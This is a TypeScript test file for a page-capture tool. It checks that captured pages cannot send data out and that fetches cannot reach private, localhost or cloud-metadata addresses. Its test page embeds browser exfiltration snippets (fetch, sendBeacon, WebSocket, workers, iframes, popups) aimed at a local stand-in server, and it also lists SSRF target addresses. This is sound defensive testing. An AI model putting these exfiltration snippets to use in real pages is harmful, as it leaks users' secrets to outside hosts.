// Lookback asks for files itself, so that a browser has no way out. Nothing here reaches the web.
import assert from 'node:assert/strict';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { after, before, test } from 'node:test';
import { gzipSync } from 'node:zlib';
import { Camera } from '../src/capture.ts';
import { follow, get, isOpen, keepOut, onward, Shelf, type Got } from '../src/web.ts';

let server: Server,
  other: Server,
  at: string,
  heard: string[] = [],
  camera: Camera;
const port = (s: Server) => (s.address() as AddressInfo).port;
/** Everything that an app could try to get something out. */
const ways = (to: string) => `<!doctype html><title>x</title><h1>Hello</h1><img src="/kept.svg"><script>
  const say = 'SECRET', all = [
    () => fetch('${to}/fetch', { method: 'POST', body: say }), () => navigator.sendBeacon('${to}/beacon', say), () => { const w = new WebSocket('${to.replace('http', 'ws')}/socket'); w.onopen = () => w.send(say); },
    () => new Worker(URL.createObjectURL(new Blob(["fetch('${to}/worker',{method:'POST',body:'x'});new WebSocket('${to.replace('http', 'ws')}/worker')"]))),
    () => new SharedWorker('/shared.js'), () => fetch('/own', { method: 'DELETE' }),
    () => { const f = document.createElement('iframe'); f.src = '${to}/frame?' + say; document.body.append(f); }, () => open('${to}/popup?' + say),
    () => { const l = document.createElement('link'); l.rel = 'preconnect'; l.href = '${to}'; document.head.append(l); }
  ];
  for (const way of all) try { Promise.resolve(way()).catch(() => {}); } catch {}
</script>`;
before(async () => {
  other = createServer((q, r) => {
    heard.push(`${q.method} ${q.url}`);
    r.writeHead(200, { 'access-control-allow-origin': '*' }).end('x');
  });
  other.on('upgrade', (q, s) => {
    heard.push(`socket ${q.url}`);
    s.destroy();
  });
  await new Promise<void>(done => {
    other.listen(0, '127.0.0.1', done);
  });
  server = createServer((q, r) => {
    if (q.method !== 'GET') heard.push(`own ${q.method} ${q.url}`);
    if (q.url === '/packed')
      return r.writeHead(200, { 'content-encoding': 'gzip', 'content-type': 'text/plain' }).end(gzipSync('unpacked'));
    if (q.url === '/moved') return r.writeHead(302, { location: '/packed' }).end();
    if (q.url === '/circle') return r.writeHead(302, { location: '/circle' }).end();
    if (q.url === '/away') return r.writeHead(302, { location: `http://127.0.0.1:${port(other)}/away` }).end();
    if (q.url === '/large') return r.writeHead(200).end(Buffer.alloc(200_000));
    if (q.url === '/kept.svg')
      return r
        .writeHead(200, { 'content-type': 'image/svg+xml' })
        .end('<svg xmlns="http://www.w3.org/2000/svg" width="90" height="40"><rect width="90" height="40"/></svg>');
    if (q.url === '/shared.js')
      return r
        .writeHead(200, { 'content-type': 'text/javascript' })
        .end(
          `fetch('http://127.0.0.1:${port(other)}/shared',{method:'POST',body:'x'}).catch(()=>{});fetch('/own',{method:'DELETE'}).catch(()=>{})`
        );
    r.writeHead(200, { 'content-type': 'text/html' }).end(
      q.url === '/form'
        ? '<h1>Mail</h1><form><input name="mail" aria-label="Your mail"><button>Next</button></form>'
        : ways(`http://127.0.0.1:${port(other)}`)
    );
  });
  await new Promise<void>(done => {
    server.listen(0, '127.0.0.1', done);
  });
  at = `http://127.0.0.1:${port(server)}`;
  camera = await Camera.open('en-US');
});
after(async () => {
  await camera?.close();
  for (const s of [server, other]) {
    s?.close();
    s?.closeAllConnections();
  }
});

test('it unpacks, tells where an address leads, and stops when there is too much', async () => {
  assert.equal((await get(`${at}/packed`)).body.toString(), 'unpacked');
  const moved = await get(`${at}/moved`);
  assert.deepEqual([moved.status, onward(moved)], [302, `${at}/packed`]);
  assert.equal((await follow(`${at}/moved`)).body.toString(), 'unpacked');
  await assert.rejects(follow(`${at}/circle`), /redirects/);
  await assert.rejects(
    follow(`${at}/away`, {}, u => u.origin === at),
    /another site/
  );
  await assert.rejects(get(`${at}/large`, { most: 1000 }), /too large/);
  assert.equal(
    (await get(`http://v1234.localhost:${port(server)}/packed`)).status,
    200,
    'every name below localhost is this computer'
  );
});
test('it knows what is outside of a home, also when a name leads into one', async () => {
  for (const host of ['courts.app', '203.0.113.7', 'a.b.co']) assert.ok(isOpen(host), host);
  for (const host of [
    'localhost',
    'v1.localhost',
    '127.0.0.1',
    '10.1.2.3',
    '192.168.1.1',
    '172.20.0.1',
    '169.254.169.254',
    '[::1]',
    '[fd00::1]',
    '[::ffff:10.0.0.1]',
    'router',
    'nas.local',
    'db.internal'
  ])
    assert.ok(!isOpen(host), host);
  await assert.rejects(get(`${at}/packed`, { outside: true }), /private network/);
  const ask = (address: string) =>
    new Promise<string>(done => {
      keepOut(((_: string, __: object, reply: (e: null, all: object[]) => void) => {
        reply(null, [
          { address: '203.0.113.7', family: 4 },
          { address, family: 4 }
        ]);
      }) as never)('trick.example.net', { all: true }, (e, all) => {
        done(e?.message ?? JSON.stringify(all));
      });
    });
  assert.match(await ask('10.0.0.3'), /private network/);
  assert.match(await ask('203.0.113.8'), /203\.0\.113\.8/);
});
test('while its picture is taken, an app cannot get anything out', async () => {
  heard = [];
  const { page } = await camera.shoot(`${at}/`, '2026-11-01T10:00:00Z');
  await new Promise(done => setTimeout(done, 1_500));
  assert.deepEqual(heard, []);
  assert.deepEqual(
    page.items.map(i => [i.kind, i.box[2]]),
    [
      ['heading', page.items[0]!.box[2]],
      ['picture', 90]
    ],
    'and still looks as it should'
  );
});

test('what every version asks others for is asked for once, and only while it is fresh', async () => {
  let asked = 0;
  const file =
    (status = 200) =>
    async (): Promise<Got> => {
      asked++;
      return { url: 'x', status, headers: {}, body: Buffer.alloc(40) };
    };
  const shelf = new Shelf(100, 60);
  const [a, b] = await Promise.all([shelf.take('a', file()), shelf.take('a', file())]);
  assert.equal(a, b);
  assert.equal(asked, 1);
  // What went wrong is asked for again.
  await shelf.take('wrong', file(500));
  await shelf.take('wrong', file(500));
  assert.equal(asked, 3);
  await assert.rejects(shelf.take('gone', () => Promise.reject(new Error('no'))));
  await shelf.take('gone', file());
  assert.equal(asked, 4);
  // Two more do not fit, so the oldest one goes.
  await shelf.take('b', file());
  await shelf.take('a', file());
  assert.equal(asked, 6);
  await new Promise(done => setTimeout(done, 80));
  await shelf.take('a', file());
  assert.equal(asked, 7);
});

test('a connection that was closed in the meantime is no missing file', async () => {
  let closed = 0;
  // Answers once on every connection, and closes it when the next question arrives.
  const server = createServer((_, response) => {
    response.writeHead(200, { connection: 'keep-alive' }).end('here');
    const { socket } = response;
    response.on('finish', () => {
      socket?.once('data', () => {
        closed++;
        socket.resetAndDestroy();
      });
    });
  });
  await new Promise<void>(done => server.listen(0, '127.0.0.1', done));
  try {
    const url = `http://127.0.0.1:${port(server)}/icon.png`;
    for (let i = 0; i < 4; i++) {
      assert.equal((await get(url)).body.toString(), 'here');
      await new Promise(done => setTimeout(done, 20));
    }
    assert.ok(closed > 0, 'at least one question arrived on a connection that closed right then');
  } finally {
    server.close();
    server.closeAllConnections();
  }
});
